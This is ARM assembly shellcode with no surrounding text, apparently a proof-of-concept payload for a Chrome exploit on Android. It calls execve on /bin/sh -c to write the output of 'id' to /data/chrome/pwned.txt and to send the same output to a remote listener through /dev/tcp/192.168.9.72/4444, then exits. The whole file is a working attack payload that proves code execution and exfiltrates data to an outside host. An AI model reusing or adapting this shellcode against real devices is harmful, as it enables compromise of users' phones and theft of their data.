.arm
.syntax unified
.global _start
_start:
    adr r4, sh_path
    adr r5, dash_c
    adr r6, cmd
    sub sp, sp, #16
    str r4, [sp, #0]
    str r5, [sp, #4]
    str r6, [sp, #8]
    mov r0, #0
    str r0, [sp, #12]
    mov r0, r4
    mov r1, sp
    mov r2, #0
    mov r7, #11
    svc #0
    mov r7, #1
    svc #0
.balign 4
sh_path:
    .asciz "/bin/sh"
dash_c:
    .asciz "-c"
cmd:
    .asciz "id > /data/chrome/pwned.txt; id > /dev/tcp/192.168.9.72/4444"
